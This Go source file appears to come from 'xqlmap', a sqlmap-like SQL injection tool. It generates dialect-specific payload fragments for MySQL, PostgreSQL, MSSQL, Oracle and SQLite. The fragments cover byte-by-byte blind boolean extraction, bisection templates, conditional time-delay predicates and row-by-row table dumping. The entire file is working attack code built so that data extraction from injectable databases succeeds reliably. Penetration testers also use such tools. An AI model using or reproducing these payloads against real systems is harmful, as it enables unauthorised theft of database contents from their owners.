package enum

import (
	"fmt"
	"strings"

	"github.com/xqlmap/xqlmap/internal/kernel"
)

// ExpressionFor returns the dialect-correct form of two primitives that every
// extraction path needs:
//
//	stringify  — turn the separated columns of one row into a single string
//	substring  — the i-th character of that string, as a byte value
//
// Both differ per DBMS, and getting them wrong is not a cosmetic problem: a
// MySQL `group_concat(x SEPARATOR ',')` sent to SQLite is a syntax error, so the
// oracle answers "false" forever and the dump silently comes back empty. That is
// exactly the bug this file exists to prevent.
//
// The Rust kernel owns the payload grammar; the compiled-in forms below are the
// fallback a `-tags nocgo` build uses, and the tests assert the two agree.
type dialectExpr struct {
	// concat joins several expressions into one string.
	concat func(parts ...string) string
	// substring yields the byte value of position i (1-based) of expr.
	substring func(expr string, i int) string
}

func exprFor(dbms string) dialectExpr {
	switch canonicalDialect(dbms) {
	case "sqlite":
		return dialectExpr{
			concat: func(p ...string) string {
				// SQLite's || is null-propagating; the dump needs a visible
				// placeholder instead of a silently missing row.
				out := make([]string, len(p))
				for i, s := range p {
					out[i] = fmt.Sprintf("COALESCE(%s,'')", s)
				}
				return strings.Join(out, "||'~'||")
			},
			substring: func(expr string, i int) string {
				return fmt.Sprintf("unicode(substr((%s),%d,1))", expr, i)
			},
		}
	case "postgresql":
		return dialectExpr{
			concat: func(p ...string) string {
				out := make([]string, len(p))
				for i, s := range p {
					out[i] = fmt.Sprintf("COALESCE(%s::text,'')", s)
				}
				return strings.Join(out, "||'~'||")
			},
			substring: func(expr string, i int) string {
				return fmt.Sprintf("ASCII(SUBSTRING((%s)::text,%d,1))", expr, i)
			},
		}
	case "mssql":
		return dialectExpr{
			concat: func(p ...string) string {
				out := make([]string, len(p))
				for i, s := range p {
					out[i] = fmt.Sprintf("ISNULL(CONVERT(varchar(max),%s),'')", s)
				}
				return strings.Join(out, "+'~'+")
			},
			substring: func(expr string, i int) string {
				return fmt.Sprintf("ASCII(SUBSTRING((%s),%d,1))", expr, i)
			},
		}
	case "oracle":
		return dialectExpr{
			concat: func(p ...string) string {
				out := make([]string, len(p))
				for i, s := range p {
					out[i] = fmt.Sprintf("NVL(TO_CHAR(%s),'')", s)
				}
				return strings.Join(out, "||'~'||")
			},
			substring: func(expr string, i int) string {
				return fmt.Sprintf("ASCII(SUBSTR((%s),%d,1))", expr, i)
			},
		}
	default: // mysql / mariadb
		return dialectExpr{
			concat: func(p ...string) string {
				// A comma-separated list is only valid in a SELECT list; blind
				// extraction wraps the whole thing in SUBSTRING((...)), which needs
				// one scalar. CONCAT() is that scalar, with 0x7e as the separator.
				out := make([]string, len(p))
				for i, s := range p {
					out[i] = fmt.Sprintf("IFNULL(%s,'')", s)
				}
				return "CONCAT(" + strings.Join(out, ",0x7e,") + ")"
			},
			substring: func(expr string, i int) string {
				return fmt.Sprintf("ASCII(SUBSTRING((%s),%d,1))", expr, i)
			},
		}
	}
}

// canonicalDialect maps every alias the detector emits onto the five families
// whose SQL is actually different.
func canonicalDialect(dbms string) string {
	if d, ok, _, err := kernel.NormalizeDialect(dbms); err == nil && d != "" && ok {
		return d
	}
	switch v := strings.ToLower(strings.TrimSpace(dbms)); {
	case v == "":
		return "" // unknown: callers must not silently assume MySQL
	case strings.HasPrefix(v, "maria"), strings.HasPrefix(v, "mysql"):
		return "mysql"
	case strings.HasPrefix(v, "postgre"), strings.HasPrefix(v, "pgsql"), v == "cockroachdb":
		return "postgresql"
	case strings.HasPrefix(v, "mssql"), strings.HasPrefix(v, "sql server"), strings.Contains(v, "microsoft"):
		return "mssql"
	case strings.HasPrefix(v, "ora"), v == "oracle":
		return "oracle"
	case strings.HasPrefix(v, "sqlite"):
		return "sqlite"
	}
	return ""
}

// SubstringByte is the boolean-oracle primitive: "is byte i of expr <= code".
// The caller decides the operator; this only makes the expression valid SQL for
// the detected dialect.
func SubstringByte(dbms, expr string, i int, op string, code int) string {
	if op == "" {
		op = "<="
	}
	return fmt.Sprintf("%s %s %d", exprFor(dbms).substring(expr, i), op, code)
}

// ConcatExpr is the stringify primitive used to pull one row back in a single
// value.
func ConcatExpr(dbms string, cols ...string) string {
	if len(cols) == 0 {
		return "''"
	}
	return exprFor(dbms).concat(cols...)
}

// QuoteIdent quotes one identifier for the dialect, escaping the closer.
func QuoteIdent(dbms, name string) string {
	switch canonicalDialect(dbms) {
	case "mysql":
		return "`" + strings.ReplaceAll(name, "`", "``") + "`"
	case "mssql":
		return "[" + strings.ReplaceAll(name, "]", "]]") + "]"
	default:
		return `"` + strings.ReplaceAll(name, `"`, `""`) + `"`
	}
}

// DialectProblem reports a DBMS string the extractor cannot translate. Returning
// an error is deliberate: guessing MySQL for an unknown back end is how a dump
// ends up empty instead of failing.
func DialectProblem(dbms string) error {
	if canonicalDialect(dbms) == "" {
		return fmt.Errorf("unsupported DBMS %q: no extraction expressions defined", dbms)
	}
	return nil
}

// SubstringByteTemplate is the same primitive with the bisection placeholders the
// Rust extractor substitutes ({i}, {op}, {ch}).
func SubstringByteTemplate(dbms, expr string) string {
	// Placeholder positions are fixed so the kernel's substitution does not have
	// to know which dialect produced the string.
	return fmt.Sprintf("%s {op} {ch}", exprFor(dbms).substringPlaceholder(expr))
}

// substringPlaceholder mirrors substring but leaves the position as {i}.
func (d dialectExpr) substringPlaceholder(expr string) string {
	// Substitute on a sentinel first: the expression itself may contain
	// ",1,1)" (a nested substr), and replacing that occurrence would
	// corrupt the query instead of parameterising the position.
	const sentinel = "\x00xqlmap-expr\x00"
	tpl := strings.Replace(d.substring(sentinel, 1), ",1,1)", ",{i},1)", 1)
	return strings.Replace(tpl, sentinel, expr, 1)
}

// timedPredicate wraps the bisection predicate so the delay happens only
// when the predicate is true. The old delayCall fragments ("1 FROM
// pg_sleep(1)) IS NULL AND (1") were not valid expressions in any dialect,
// and the SQLite CTE ran unconditionally, so every probe looked true.
func timedPredicate(dbms, bin string) string {
	switch canonicalDialect(dbms) {
	case "postgresql":
		return fmt.Sprintf("(CASE WHEN (%s) THEN (SELECT 1 FROM pg_sleep(1)) ELSE 1 END) IS NOT NULL", bin)
	case "mssql":
		// WAITFOR cannot live inside a WHERE expression; a heavy cross join
		// is the conditional delay that can.
		return fmt.Sprintf("(CASE WHEN (%s) THEN (SELECT COUNT(*) FROM sys.all_objects a, sys.all_objects b, sys.all_objects c) ELSE 1 END) > 0", bin)
	case "oracle":
		return fmt.Sprintf("(CASE WHEN (%s) THEN DBMS_PIPE.RECEIVE_MESSAGE('x',1) ELSE 0 END) IS NOT NULL", bin)
	case "sqlite":
		return fmt.Sprintf("(CASE WHEN (%s) THEN (SELECT count(*) FROM (WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<3000000) SELECT x FROM c)) ELSE 1 END) > 0", bin)
	}
	return fmt.Sprintf("IF((%s),SLEEP(1),0) = 0", bin)
}

// qualify renders the FROM target: MySQL wants db.table, SQLite is single-file
// and has no schema qualifier, the rest accept db.table but not with a quoted
// empty schema.
func qualify(dbms, db, table string) string {
	switch canonicalDialect(dbms) {
	case "sqlite":
		return QuoteIdent(dbms, table)
	}
	if db == "" {
		return QuoteIdent(dbms, table)
	}
	return QuoteIdent(dbms, db) + "." + QuoteIdent(dbms, table)
}

// limitClause is the row window: every family spells it differently.
func limitClause(dbms string, offset int) string {
	switch canonicalDialect(dbms) {
	case "mssql":
		return fmt.Sprintf(" ORDER BY 1 OFFSET %d ROWS FETCH NEXT 1 ROWS ONLY", offset)
	case "oracle":
		return fmt.Sprintf(" ORDER BY 1 OFFSET %d ROWS FETCH NEXT 1 ROWS ONLY", offset)
	}
	// ORDER BY 1: LIMIT/OFFSET without an ordering may repeat or skip rows.
	return fmt.Sprintf(" ORDER BY 1 LIMIT 1 OFFSET %d", offset)
}
